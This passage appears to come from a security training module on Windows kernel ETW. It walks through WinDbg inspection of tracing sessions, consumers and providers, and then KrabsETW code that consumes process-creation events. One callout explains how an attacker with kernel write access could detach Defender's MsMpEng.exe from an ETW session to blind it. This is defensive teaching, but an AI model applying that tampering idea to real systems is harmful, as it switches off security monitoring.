    EtwRegister(&MemoryProvGuid, EtwpCrimsonProvEnableCallback, 536870913LL, &EtwpMemoryProvRegHandle);
    EtwRegister(&MS_Windows_Kernel_AppCompat_Provider, 0LL, 0LL, &EtwAppCompatProvRegHandle);
    EtwRegister(&KernelAuditApiCallsGuid, 0LL, 0LL, &EtwApiCallsProvRegHandle);
    EtwRegister(&CVEAuditProviderGuid, 0LL, 0LL, &EtwCVEAuditProvRegHandle);
    EtwRegister(&ThreatIntProviderGuid, 0LL, 0LL, &EtwThreatIntProvRegHandle);
    EtwRegister(&MS_Windows_Security_LPAC_Provider, 0LL, 0LL, &EtwLpacProvRegHandle);
    EtwRegister(&MS_Windows_Security_Adminless_Provider, 0LL, 0LL, &EtwAdminlessProvRegHandle);
    EtwRegister(&SecurityMitigationsProviderGuid, 0LL, 0LL, &EtwSecurityMitigationsRegHandle);

	<SNIP>

  return result;
}
```

For additional information, the following [article](https://www.elastic.co/security-labs/kernel-etw-best-etw) by John Uhlmann from Elastic discusses some specific features of ETW kernel providers.

---

## ETW Kernel Structures 101

In this part of the section, we will focus on some of the kernel-level representations of ETW elements in Windows. Specifically, we will use WinDbg to examine how the kernel tracks the processes currently consuming data in an ETW session, and then enumerate the providers supplying data to that session.

If the test machine is not yet running in debug mode, refer to the [introduction](https://academy.hackthebox.com/module/303/section/3525#:~:text=Enabling%20Kernel%20Debugging%20on%20the%20Testing%20machine) and follow the steps to enable it and connect using WinDbg.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Please note that Windows Defender's Real Time Protection should be enabled at this point.
    </div>
</div>

We can list all active ETW tracing sessions in WinDbg, while in kernel debugging mode, by using the `!wmitrace.strdump` command. This lets us retrieve each session’s identifier, the address of its kernel representation, and its name, corresponding to the ETW tracing sessions we previously listed with `logman query -ets`:

```shell
0: kd> !wmitrace.strdump

(WmiTrace) StrDump Generic
  LoggerContext Array @ 0xFFFFC6896C51F8C0 [80 Elements]
    Logger Id 0x02 @ 0xFFFFC6896C5C1600 Named 'Circular Kernel Context Logger'
    Logger Id 0x03 @ 0xFFFFC6896C5D8040 Named 'Eventlog-Security'
    Logger Id 0x04 @ 0xFFFFC6896C5C3040 Named 'DefenderApiLogger'
    Logger Id 0x05 @ 0xFFFFC6896C5C9380 Named 'DefenderAuditLogger'
    Logger Id 0x06 @ 0xFFFFC6896C5C9980 Named 'DiagLog'
    Logger Id 0x07 @ 0xFFFFC6896C5D2040 Named 'Diagtrack-Listener'
    Logger Id 0x08 @ 0xFFFFC6896C5D2600 Named 'EventLog-Application'
    Logger Id 0x09 @ 0xFFFFC6896C5D8600 Named 'EventLog-System'
    Logger Id 0x0a @ 0xFFFFC6896C5DE040 Named 'LwtNetLog'
    Logger Id 0x0b @ 0xFFFFC6896C5DE600 Named 'Microsoft-Windows-Rdp-Graphics-RdpIdd-Trace'
    Logger Id 0x0c @ 0xFFFFC6896C5E7040 Named 'NetCore'
    Logger Id 0x0d @ 0xFFFFC6896C5E7600 Named 'NtfsLog'
    Logger Id 0x0e @ 0xFFFFC6896C5ED040 Named 'RadioMgr'
    Logger Id 0x10 @ 0xFFFFC6896C606040 Named 'ReFSLog'
    Logger Id 0x11 @ 0xFFFFC6896C606600 Named 'UBPM'
    Logger Id 0x12 @ 0xFFFFC6896C60A8C0 Named 'WdiContextLog'
    Logger Id 0x13 @ 0xFFFFC6896C4AB8C0 Named 'WiFiSession'
    Logger Id 0x14 @ 0xFFFFC6896FAA2A40 Named 'WindowsUpdate_trace_log'
    Logger Id 0x15 @ 0xFFFFC689720C4A00 Named 'umstartup'
    Logger Id 0x16 @ 0xFFFFC68972878A40 Named 'WINNETESP'
    Logger Id 0x17 @ 0xFFFFC689723846C0 Named 'SleepStudyTraceSession'
    Logger Id 0x18 @ 0xFFFFC68971675A00 Named 'COM'
    Logger Id 0x19 @ 0xFFFFC689716749C0 Named 'Terminal-Services-LSM'
    Logger Id 0x1a @ 0xFFFFC689710AA940 Named 'Terminal-Services-RCM'
    Logger Id 0x1b @ 0xFFFFC68972BA7040 Named 'UserMgr'
    Logger Id 0x1d @ 0xFFFFC68973179580 Named 'WFP-IPsec Diagnostics'
    Logger Id 0x1e @ 0xFFFFC68973221040 Named 'MpWppCoreTracing-20250525-070040-00000003-100000000'
    Logger Id 0x1f @ 0xFFFFC6897340DA00 Named 'NetCfgTrace'
    Logger Id 0x20 @ 0xFFFFC68973456040 Named 'MpWppTracing-20250525-140040-00000003-fffffffeffffffff'
    Logger Id 0x21 @ 0xFFFFC6897359E800 Named 'ScreenOnPowerStudyTraceSession'
    Logger Id 0x22 @ 0xFFFFC68972C25400 Named 'Microsoft.Windows.Remediation'
    Logger Id 0x23 @ 0xFFFFC6896F3A9A00 Named 'SHS-05252025-070058-7-1ff'
```

Each object representing an ETW tracing session can be represented by the `WMI_LOGGER_CONTEXT` structure. This structure notably includes the `Consumers` member, which is a doubly linked list entry of type `LIST_ENTRY`. It represents a pointer to an entry in a doubly linked list and contains pointers to the next and previous elements in the list.

`Consumers` is a list of all processes that `consume` data from the ETW session. In the example below, we focus on all the processes consuming data from the `DefenderApiLogger` tracing session, which appears to be registered or used by Windows Defender and whose address here is `0xFFFFC6896C5C3040`:

```shell
0: kd> dx &((nt!_WMI_LOGGER_CONTEXT*)0xFFFFC6896C5C3040)->Consumers

&((nt!_WMI_LOGGER_CONTEXT*)0xFFFFC6896C5C3040)->Consumers                 : 0xffffc6896c5c3188 [Type: _LIST_ENTRY *]

    [+0x000] Flink            : 0xffffc6896fb98ed0 [Type: _LIST_ENTRY *]
    [+0x008] Blink            : 0xffffc6896fb98ed0 [Type: _LIST_ENTRY *]
```

Each member of the doubly linked list is of type `ETW_REALTIME_CONSUMER`, and the list of consumers is linked through the `Links` member within this structure. We can then use the `FromListEntry` function to iterate over all consumers of this doubly linked list, and retrieve their names from the `ProcessObject` member, which is a pointer to the process’s kernel object (`EPROCESS`):

```shell
0: kd> dx @$consumers = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)0xffffc6896c5c3188, "nt!_ETW_REALTIME_CONSUMER", "Links")
                
    [0x0]            [Type: _ETW_REALTIME_CONSUMER]
```

We observe that there is only one process registered in this ETW session, and it corresponds to `MsMpEng.exe`, a user-mode process belonging to `Windows Defender`:

```shell
0: kd> dx @$consumers.Select(p => (char*)p.ProcessObject->ImageFileName)

    [0x0]            : 0xffffc68973098628 : "MsMpEng.exe" [Type: char *]
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">If you disable Real Time Protection in Windows Defender, <code>MsMpEng.exe</code> will no longer appear as a consumer. Thus, one way an attacker with write access to the kernel, such as through a vulnerable driver, could neutralize ETW is by <code>detaching</code> the process from the doubly linked list, effectively making it no longer registered as a consumer of the session.
</p>
    </div>
</div>

Let's now look at how we can enumerate all the providers that are registered for a ETW session and supplying their data to it. 

The global variable `nt!EtwpHostSiloState`, of type [ETW_SILODRIVERSTATE](https://www.geoffchappell.com/studies/windows/km/ntoskrnl/inc/ntos/etwp/etw_silodriverstate.htm), points to extensive ETW metadata. In particular, it includes a [hash map](https://en.wikipedia.org/wiki/Hash_table) composed of objects of type [ETW_HASH_BUCKET](https://www.geoffchappell.com/studies/windows/km/ntoskrnl/api/etw/register/hash_bucket.htm):

```shell
0: kd> dx (*(nt!_ETW_SILODRIVERSTATE*)&nt!EtwpHostSiloState)->EtwpGuidHashTable

	<SNIP> : [Type: _ETW_HASH_BUCKET [64]]

    [0]              [Type: _ETW_HASH_BUCKET]
    [1]              [Type: _ETW_HASH_BUCKET]
    [2]              [Type: _ETW_HASH_BUCKET]
    [3]              [Type: _ETW_HASH_BUCKET]
    [4]              [Type: _ETW_HASH_BUCKET]
   
    <SNIP>
```

`EtwpGuidHashTable` consists of 64 [Hash Buckets](https://www.databricks.com/glossary/hash-buckets) of type `ETW_HASH_BUCKET`. This structure helps organize and manage ETW event providers efficiently by acting as a hash table entry. Each `ETW_HASH_BUCKET` contains a linked list of provider registration entries (`ETW_REG_ENTRY`) that share the same hash key, enabling quick lookup, insertion, and removal of providers during event tracing operations. This optimizes performance by reducing search time when enabling or disabling events or routing event data.

Without diving deep into the underlying structures, and how the mapping is done, here is a (rather long) command that allows us to enumerate the GUIDs of the providers for each ETW session on the system directly from the kernel. The index of the first-level object is the ID, which corresponds to the `Logger Id` of the ETW session. In the snippet below, we can see the GUIDs of the ETW providers that are registered to supply events to the ETW sessions identified by `Logger Ids 4 and 6`, i.e., `DefenderApiLogger` and `DiagLog`. The `Logger Ids` are filtered using `Where` at the end of each command.

```shell
0: kd> dx @$silo = (ntkrnlmp!_ETW_SILODRIVERSTATE*)*((void**)&nt!EtwpHostSiloState) 

0: kd> dx -r2 ((nt!_ETW_HASH_BUCKET (*)[64])@$silo->EtwpGuidHashTable)->SelectMany(b => b.ListHead.SelectMany(x => Debugger.Utility.Collections.FromListEntry(x, "ntkrnlmp!_ETW_GUID_ENTRY", "GuidList").Where(g => g->ProviderEnableInfo.IsEnabled == 1)))->SelectMany(g => g.EnableInfo.Where(y => y.IsEnabled != 0).Select(y => new {Guid = g.Guid, LoggerId = y.LoggerId})).Where(l => l.LoggerId == 0x4)

    [0x0]           
        Guid             : {A68CA8B7-004F-D7B6-A698-07E2DE0F1F5D} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
    [0x1]           
        Guid             : {FC65DDD8-D6EF-4962-83D5-6E5CFE9CE148} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
    [0x2]           
        Guid             : {FAE10392-F0AF-4AC0-B8FF-9F4D920C3CDF} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
    [0x3]           
        Guid             : {F4E1897C-BB5D-5668-F1D8-040F4D8DD344} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
    [0x4]           
        Guid             : {E02A841C-75A3-4FA7-AFC8-AE09CF9B7F23} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
    [0x5]           
        Guid             : {EF1CC15B-46C1-414E-BB95-E76B077BD51E} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
    [0x6]           
        Guid             : {1EDEEE53-0AFE-4609-B846-D8C0B2075B1F} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
    [0x7]           
        Guid             : {85A62A0D-7E17-485F-9D4F-749A287193A6} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
    [0x8]           
        Guid             : {C688CF83-9945-5FF6-0E1E-1FF1F8A2EC9A} [Type: _GUID]
        LoggerId         : 0x4 [Type: unsigned short]
		
		
0: kd> dx -r2 ((nt!_ETW_HASH_BUCKET (*)[64])@$silo->EtwpGuidHashTable)->SelectMany(b => b.ListHead.SelectMany(x => Debugger.Utility.Collections.FromListEntry(x, "ntkrnlmp!_ETW_GUID_ENTRY", "GuidList").Where(g => g->ProviderEnableInfo.IsEnabled == 1)))->SelectMany(g => g.EnableInfo.Where(y => y.IsEnabled != 0).Select(y => new {Guid = g.Guid, LoggerId = y.LoggerId})).Where(l => l.LoggerId == 0x6)

    [0x0]           
        Guid             : {16A1ADC1-9B7F-4CD9-94B3-D8296AB1B130} [Type: _GUID]
        LoggerId         : 0x6 [Type: unsigned short]
    [0x1]           
        Guid             : {EEF54E71-0661-422D-9A98-82FD4940B820} [Type: _GUID]
        LoggerId         : 0x6 [Type: unsigned short]
    [0x2]           
        Guid             : {9C205A39-1250-487D-ABD7-E831C6290539} [Type: _GUID]
        LoggerId         : 0x6 [Type: unsigned short]
    [0x3]           
        Guid             : {CFC18EC0-96B1-4EBA-961B-622CAEE05B0A} [Type: _GUID]
        LoggerId         : 0x6 [Type: unsigned short]
    [0x4]           
        Guid             : {2FF3E6B7-CB90-4700-9621-443F389734ED} [Type: _GUID]
        LoggerId         : 0x6 [Type: unsigned short]
    [0x5]           
        Guid             : {C02AFC2B-E24E-4449-AD76-BCC2C2575EAD} [Type: _GUID]
        LoggerId         : 0x6 [Type: unsigned short]
    [0x6]           
        Guid             : {7B563579-53C8-44E7-8236-0F87B9FE6594} [Type: _GUID]
        LoggerId         : 0x6 [Type: unsigned short]
	
	<SNIP>
	
```

To identify the `GUID` of a kernel ETW provider, we can leverage the provider's handle. We can use the `x` command in WinDbg to enumerate all the handles of kernel ETW providers:

```shell
0: kd> x nt!Etw*Handle

fffff803`4c831a78 nt!EtwpEventTracingProvRegHandle = <no type information>
fffff803`4c831ac8 nt!EtwpDiskProvRegHandle = <no type information>
fffff803`4c27dcc4 nt!EtwpRealtimeDisconnectConsumerByHandle (EtwpRealtimeDisconnectConsumerByHandle)
fffff803`4c5e27bc nt!EtwpTraceHandle (EtwpTraceHandle)
fffff803`4c831aa0 nt!EtwCVEAuditProvRegHandle = <no type information>
fffff803`4c5e8214 nt!EtwpGetPrivateSessionTraceHandle (EtwpGetPrivateSessionTraceHandle)
fffff803`4c831a68 nt!EtwAppCompatProvRegHandle = <no type information>
fffff803`4c831a70 nt!EtwpMemoryProvRegHandle = <no type information>
fffff803`4c8318a8 nt!EtwThreatIntProvRegHandle = <no type information>
fffff803`4c8317a0 nt!EtwpSecurityKeyHandle = <no type information>
fffff803`4c831ad0 nt!EtwpNetProvRegHandle = <no type information>
fffff803`4c5e8100 nt!EtwpDemuxPrivateTraceHandle (EtwpDemuxPrivateTraceHandle)
fffff803`4c8317a8 nt!EtwpMutableSecurityKeyHandle = <no type information>
fffff803`4c831a90 nt!EtwSecurityMitigationsRegHandle = <no type information>
fffff803`4c952010 nt!EtwpRegTraceHandle = <no type information>
fffff803`4c831a88 nt!EtwCpuStarvationProvRegHandle = <no type information>
fffff803`4c831ad8 nt!EtwpPsProvRegHandle = <no type information>
fffff803`4bf66c64 nt!EtwGetProviderIdFromHandle (EtwGetProviderIdFromHandle)
fffff803`4c5e0cec nt!EtwTraceDuplicateHandle (EtwTraceDuplicateHandle)
fffff803`4c831a80 nt!EtwpFileProvRegHandle = <no type information>
fffff803`4c8318a0 nt!EtwApiCallsProvRegHandle = <no type information>
fffff803`4c831898 nt!EtwKernelProvRegHandle = <no type information>
fffff803`4c831a98 nt!EtwLpacProvRegHandle = <no type information>
```

Each handle to a kernel provider is an object of type `ETW_REG_ENTRY`. This structure includes, among other members, `GuidEntry`, which provides the provider's GUID. In the following example, we retrieve the GUIDs of two kernel providers: `Microsoft-Windows-Kernel-Process` and `Microsoft-Windows-Kernel-Registry`:

```shell
0: kd> dx (*(_ETW_REG_ENTRY**)&nt!EtwKernelProvRegHandle)->GuidEntry->Guid
(*(_ETW_REG_ENTRY**)&nt!EtwKernelProvRegHandle)->GuidEntry->Guid                 : {A68CA8B7-004F-D7B6-A698-07E2DE0F1F5D} [Type: _GUID]
    [<Raw View>]     [Type: _GUID]
	
0: kd> dx (*(_ETW_REG_ENTRY**)&nt!EtwpRegTraceHandle)->GuidEntry->Guid
(*(_ETW_REG_ENTRY**)&nt!EtwpRegTraceHandle)->GuidEntry->Guid                 : {70EB4F03-C1DE-4F73-A051-33D13D5413BD} [Type: _GUID]
    [<Raw View>]     [Type: _GUID]
```

We will delve a bit more into the ETW kernel structures later on, particularly when covering the `ETW Threat Intelligence` provider.

---

## KrabsETW

<a href="https://github.com/microsoft/krabsetw">KrabsEtw</a> is a C++ and .NET wrapper that provides abstraction layers for low-level functions that interoperate with ETW components, such as ETW `session creation and management`, `provider subscription`, `callback registration` and so on. This is the wrapper we will rely on for crafting C++ artefacts that interact with the ETW components.

<div class="alert alert-warning fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Please note that KrabsETW is only supported with Visual Studio 2015 and above (MSVC++ 14.0). Also, it requires a C++ version greater than C++17.
</div>

The C++ version can be configured in Visual Studio by right-clicking on the project, then navigating to `Properties → General → C++ Language Standard`:

![Property pages for KernelThreatIntelligenceProvider. Configuration set to Active(Release) and Platform to Active(x64). "General" is selected under Configuration Properties. Shows settings like Output Directory, Target Name, and C++ Language Standard, with ISO C++20 selected.](images/module-303-009.png)

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The Visual Studio solution located at <code>C:\Kernel-Telemetry-Dev\ETW-Artefacts</code> (on the developement machine) contains all the C++ source code for the ETW artifacts discussed in the related sections. All projects within the solution are preconfigured, so no additional setup is required. Any configuration instructions only apply if you're creating <code>your own solution/projects</code> from scratch. This applies to all configuration instructions throughout this module.
</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Note that the  <code>Microsoft.O365.Security.Krabsetw.4.4.2</code> package is provided in the module resources and can be found under <code>C:\Kernel-Telemetry-Dev\</code> on the development machine.</p>
    </div>
</div>

There are two ways to integrate KrabsETW. One option is to use `nuget.exe`. To do this, first download the [nuget.exe](https://dist.nuget.org/win-x86-commandline/latest/nuget.exe) binary, then use it to install the [Microsoft.O365.Security.Krabsetw package](https://www.nuget.org/packages/Microsoft.O365.Security.Krabsetw).

```powershell
PS C:\> wget https://dist.nuget.org/win-x86-commandline/latest/nuget.exe -O nuget.exe

PS C:\> .\nuget.exe install Microsoft.O365.Security.Krabsetw
```

We can then integrate within our project the `krabs.hpp` header file found in the following directory hierarchy:

```cpp
#include "..\..\Microsoft.O365.Security.Krabsetw.4.4.2\lib\native\include\krabs.hpp"
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The package does not contain any <code>.dll</code> or <code>.lib</code> files; it is simply a wrapper around ETW-related Win32/Native APIs.</p>
    </div>
</div>

The second alternative is to clone the repository and integrate the `krabs.hpp` header file into our project as follows.

```powershell
PS C:\> git clone https://github.com/microsoft/krabsetw.git
```

```cpp
#include "..\krabsetw\krabs\krabs.hpp"
```

We must also run our program with administrator privileges, especially when accessing providers that supply kernel-level information. Without the necessary permissions, we will encounter an error indicating insufficient rights:

![Code snippet showing a switch statement on status. Handles cases like ERROR_ALREADY_EXISTS, ERROR_INVALID_PARAMETER, and others, throwing specific krabs exceptions such as trace_already_registered() and need_to_be_admin_failure(). Default case throws unexpected_error(status).](images/module-303-010.png)

Thus, to require our program to run with administrator privileges on Visual Studio, go to `Project Properties -> Linker -> Manifest File`, then set UAC execution level to `requireAdministrator (/level='requireAdministrator')`. Since we already have administrator privileges on the development machine, we don't need to do this on it.

Let's now look at a concrete example of using KrabsETW to consume ETW data originating from the kernel.


# Kernel Process Provider & Stack Tracing

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

- **ETW Explorer.exe**: `C:\Kernel-Telemetry-Dev\Tools\EtwExplorer\EtwExplorer.exe`
- **KernelProcessProvider.exe**: `C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\EtwExplorer.exe`
- **EtwStackTracing.exe**: `C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\EtwStackTracing.exe`

---

The first kernel ETW provider we're going to explore is `Microsoft-Windows-Kernel-Process`, which will provide us, among other things, with information relating to the creation or termination of processes and threads in real time, as well as image loading. 

```shell
C:\> logman query providers | findstr /I "Microsoft-Windows-Kernel-Process"
Microsoft-Windows-Kernel-Process         {22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}
```

The information offered by this provider is extensive, we can check the events reported by this provider using `logman`. 

```shell
C:\> logman query providers "Microsoft-Windows-Kernel-Process"

<SNIP>

-------------------------------------------------------------------------------
0x0000000000000010  WINEVENT_KEYWORD_PROCESS
0x0000000000000020  WINEVENT_KEYWORD_THREAD
0x0000000000000040  WINEVENT_KEYWORD_IMAGE
0x0000000000000080  WINEVENT_KEYWORD_CPU_PRIORITY
0x0000000000000100  WINEVENT_KEYWORD_OTHER_PRIORITY
0x0000000000000200  WINEVENT_KEYWORD_PROCESS_FREEZE
0x0000000000000400  WINEVENT_KEYWORD_JOB
0x0000000000000800  WINEVENT_KEYWORD_ENABLE_PROCESS_TRACING_CALLBACKS
0x0000000000001000  WINEVENT_KEYWORD_JOB_IO
0x0000000000002000  WINEVENT_KEYWORD_WORK_ON_BEHALF
0x0000000000004000  WINEVENT_KEYWORD_JOB_SILO
0x8000000000000000  Microsoft-Windows-Kernel-Process/Analytic
```

The `WINEVENT_KEYWORD_PROCESS` event will provide information on the state of a process when it is created or terminated. `WINEVENT_KEYWORD_THREAD` will do the same for threads, and `WINEVENT_KEYWORD_IMAGE` for image loading or unloading by a process. Other events, such as `WINEVENT_KEYWORD_CPU_PRIORITY` will provide events relating to the change of priority level at the CPU level. There are also events such as `WINEVENT_KEYWORD_JOB`, which notify and provide information on [job](https://learn.microsoft.com/en-us/windows/win32/procthread/job-objects) creation and termination. We'll concentrate here on the first three types of events.

To obtain more details on these events, the tasks they handle, and the information they provide, we need access to the provider manifest. Open source tools, such as [etw-providers-docs](https://github.com/repnz/etw-providers-docs/tree/master), provide manifests for a large set of built-in providers, depending on the Windows version.

We can also use the <a href="https://github.com/zodiacon/EtwExplorer">EtwExplorer</a> tool (`C:\Kernel-Telemetry-Dev\Tools\EtwExplorer\EtwExplorer.exe`) to obtain the XML manifest of any ETW provider under the Windows version we are using.

We then select the provider we're interested in, in this case `Microsoft-Windows-Kernel-Process`:

![ETW Explorer interface for selecting ETW Provider. Search for "Kernel-Process" with results showing "Microsoft-Windows-Kernel-Process" and "Microsoft-Windows-Kernel-Processor-Power," each with a GUID. Option to close the current manifest is checked.](images/module-303-012.png)

We'll find the provider's XML manifest, which details the events and their associated information, in the current version of Windows:

![XML code for an instrumentation manifest. Defines a provider named "Microsoft-Windows-Kernel-Process" with a GUID. Lists keywords like "WINEVENT_KEYWORD_PROCESS" and tasks such as "ProcessStart" and "ImageLoad," each with messages and values.](images/module-303-011.png)

Let's take a closer look at the [latest version of the Microsoft-Windows-Kernel-Process provider](https://github.com/repnz/etw-providers-docs/blob/master/Manifests-Win10-18990/Microsoft-Windows-Kernel-Process.xml). In this file, we'll find the events and their corresponding masks, which we will use later to filter the relevant events with KrabsETW.

```xml
  <events>
   <provider name="Microsoft-Windows-Kernel-Process" guid="{22fb2cd6-0e7b-422b-a0c7-2fad1fd0e716}" resourceFileName="Microsoft-Windows-Kernel-Process" messageFileName="Microsoft-Windows-Kernel-Process" symbol="MicrosoftWindowsKernelProcess" source="Xml" >
    <keywords>
     <keyword name="WINEVENT_KEYWORD_PROCESS" message="$(string.keyword_WINEVENT_KEYWORD_PROCESS)" mask="0x10"/>
     <keyword name="WINEVENT_KEYWORD_THREAD" message="$(string.keyword_WINEVENT_KEYWORD_THREAD)" mask="0x20"/>
     <keyword name="WINEVENT_KEYWORD_IMAGE" message="$(string.keyword_WINEVENT_KEYWORD_IMAGE)" mask="0x40"/>
	 <SNIP>
```

Next, we have an overview of the tasks managed by these events, which include the `creation`, `deletion`, and `unloading` of `processes`, `threads`, and `images`. Each task is assigned an ID for identification:

```xml
    <tasks>
     <task name="task_0" message="$(string.task_task_0)" value="0"/>
     <task name="ProcessStart" message="$(string.task_ProcessStart)" value="1"/>
     <task name="ProcessStop" message="$(string.task_ProcessStop)" value="2"/>
     <task name="ThreadStart" message="$(string.task_ThreadStart)" value="3"/>
     <task name="ThreadStop" message="$(string.task_ThreadStop)" value="4"/>
     <task name="ImageLoad" message="$(string.task_ImageLoad)" value="5"/>
     <task name="ImageUnload" message="$(string.task_ImageUnload)" value="6"/>
	 <SNIP>
```

Each event can have multiple versions (e.g., `ProcessStart`, `ProcessStart_V1`, and `ProcessStart_V2`), enabling to extend or modify the collected data while ensuring compatibility with previous versions:

```xml
 <events>
     <event value="1" symbol="ProcessStart" version="0" task="ProcessStart" opcode="win:Start" level="win:Informational" keywords="WINEVENT_KEYWORD_PROCESS" template="ProcessStartArgs"/>
     <event value="1" symbol="ProcessStart_V1" version="1" task="ProcessStart" opcode="win:Start" level="win:Informational" keywords="WINEVENT_KEYWORD_PROCESS" template="ProcessStartArgs_V1"/>
     <event value="1" symbol="ProcessStart_V2" version="2" task="ProcessStart" opcode="win:Start" level="win:Informational" keywords="WINEVENT_KEYWORD_PROCESS" template="ProcessStartArgs_V2"/>
     <event value="1" symbol="ProcessStart_V3" version="3" task="ProcessStart" opcode="win:Start" level="win:Informational" keywords="WINEVENT_KEYWORD_PROCESS" template="ProcessRundownArgs_V1"/>
     <event value="2" symbol="ProcessStop" version="0" task="ProcessStop" opcode="win:Stop" level="win:Informational" keywords="WINEVENT_KEYWORD_PROCESS" template="ProcessStopArgs"/>
     <event value="2" symbol="ProcessStop_V1" version="1" task="ProcessStop" opcode="win:Stop" level="win:Informational" keywords="WINEVENT_KEYWORD_PROCESS" template="ProcessStopArgs_V1"/>
     <event value="2" symbol="ProcessStop_V2" version="2" task="ProcessStop" opcode="win:Stop" level="win:Informational" keywords="WINEVENT_KEYWORD_PROCESS" template="ProcessStopArgs_V2"/>
     <event value="3" symbol="ThreadStart" version="0" task="ThreadStart" opcode="win:Start" level="win:Informational" keywords="WINEVENT_KEYWORD_THREAD" template="ThreadStartArgs"/>
     <event value="3" symbol="ThreadStart_V1" version="1" task="ThreadStart" opcode="win:Start" level="win:Informational" keywords="WINEVENT_KEYWORD_THREAD" template="ThreadStartArgs_V1"/>
     <event value="4" symbol="ThreadStop" version="0" task="ThreadStop" opcode="win:Stop" level="win:Informational" keywords="WINEVENT_KEYWORD_THREAD" template="ThreadStartArgs"/>
     <event value="4" symbol="ThreadStop_V1" version="1" task="ThreadStop" opcode="win:Stop" level="win:Informational" keywords="WINEVENT_KEYWORD_THREAD" template="ThreadStopArgs_V1"/>
     <event value="5" symbol="ImageLoad" version="0" task="ImageLoad" level="win:Informational" keywords="WINEVENT_KEYWORD_IMAGE" template="ImageLoadArgs"/>
     <event value="6" symbol="ImageUnload" version="0" task="ImageUnload" level="win:Informational" keywords="WINEVENT_KEYWORD_IMAGE" template="ImageLoadArgs"/>
```

Each of these versions is associated with a `template`, defined within the `template` parameter, that defines what information the consumer can collect for this variant of the event. In other words, we can collect different information depending on the variant we want to work with.

For instance, the template `ProcessStartArgs_V1` collects six pieces of information: The `ProcessID`, `CreateTime`, `ParentProcessID`, `SessionID`, `Flags`, and `ImageName`:

```xml
     <template tid="ProcessStartArgs_V1">
      <data name="ProcessID" inType="win:UInt32"/>
      <data name="CreateTime" inType="win:FILETIME"/>
      <data name="ParentProcessID" inType="win:UInt32"/>
      <data name="SessionID" inType="win:UInt32"/>
      <data name="Flags" inType="win:UInt32"/>
      <data name="ImageName" inType="win:UnicodeString"/>
     </template>
```

`ProcessStartArgs_V2` enables the collection of additional information, such as the `image checksum`, the `compilation timestamp` of the executable, the `package name` (relevant for [UWP](https://learn.microsoft.com/en-us/windows/uwp/get-started/universal-application-platform-guide) applications), and the `application ID`:

```xml
     <template tid="ProcessStartArgs_V2">
      <data name="ProcessID" inType="win:UInt32"/>
      <data name="CreateTime" inType="win:FILETIME"/>
      <data name="ParentProcessID" inType="win:UInt32"/>
      <data name="SessionID" inType="win:UInt32"/>
      <data name="Flags" inType="win:UInt32"/>
      <data name="ImageName" inType="win:UnicodeString"/>
      <data name="ImageChecksum" inType="win:UInt32"/>
      <data name="TimeDateStamp" inType="win:UInt32"/>
      <data name="PackageFullName" inType="win:UnicodeString"/>
      <data name="PackageRelativeAppId" inType="win:UnicodeString"/>
     </template>
```

Now that we know how to find our way around a provider's XML manifest, let's see how we can use `KrabsETW` to consume the information it produces.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>KernelProcessProvider</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\ETW-Artefacts\KernelProcessProvider.sln</code>) contains all of the code demonstrated here.</p>
    </div>
</div>

First, integrate the `krabs.hpp` header file, then any headers we may need:

```cpp
#include "../../Microsoft.O365.Security.Krabsetw.4.4.2/lib/native/include/krabs.hpp"
#include <windows.h>
#include <iostream>
#include <winioctl.h>

using namespace krabs;
```

An event callback function accepts two parameters: the [EVENT_RECORD](https://learn.microsoft.com/en-us/windows/win32/api/evntcons/ns-evntcons-event_record) structure, which provides the event’s identifier, timestamp, data, and metadata; and `trace_context`, which supplies contextual information for the active trace session.

Here, we define our callback to extract process creation details based on the `ProcessStartArgs_V1` template. In the manifest, `ProcessStart` has the ID `1`, so we filter events to only handle those related to process creation. For each field, we define a variable matching its expected type as specified in the manifest. The callback will also print the required details:

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Note that we'll need to convert a 
            <a href="https://learn.microsoft.com/en-us/windows/win32/api/minwinbase/ns-minwinbase-filetime"><code>FILETIME</code></a> 
            into a 
            <a href="https://learn.microsoft.com/en-us/windows/win32/api/minwinbase/ns-minwinbase-systemtime"><code>SYSTEMTIME</code></a> 
            to get the time in the right format. We'll use the 
            <a href="https://learn.microsoft.com/en-us/windows/win32/api/timezoneapi/nf-timezoneapi-filetimetosystemtime"><code>FileTimeToSystemTime</code></a> 
            function for this.
        </p>
    </div>
</div>

```cpp
void ProcessMicrosoftKernelProcessEvent(const EVENT_RECORD& record, const trace_context& trace_context) {

    krabs::schema schema(record, trace_context.schema_locator);
    krabs::parser parser(schema);

    SYSTEMTIME st;

    if (schema.event_id() == 1) {

        std::wcout << L"[+] " << (wchar_t*)schema.task_name() << std::endl;

        auto processId = parser.parse<uint32_t>(L"ProcessID");
        auto createTime = parser.parse<FILETIME>(L"CreateTime");
        auto parentProcessId = parser.parse<uint32_t>(L"ParentProcessID");
        auto sessionId = parser.parse<uint32_t>(L"SessionID");
        auto imageName = parser.parse<std::wstring>(L"ImageName");

        std::cout << "[+] Process created" << std::endl;

        std::cout << "\t[*] PID: " << processId << std::endl;
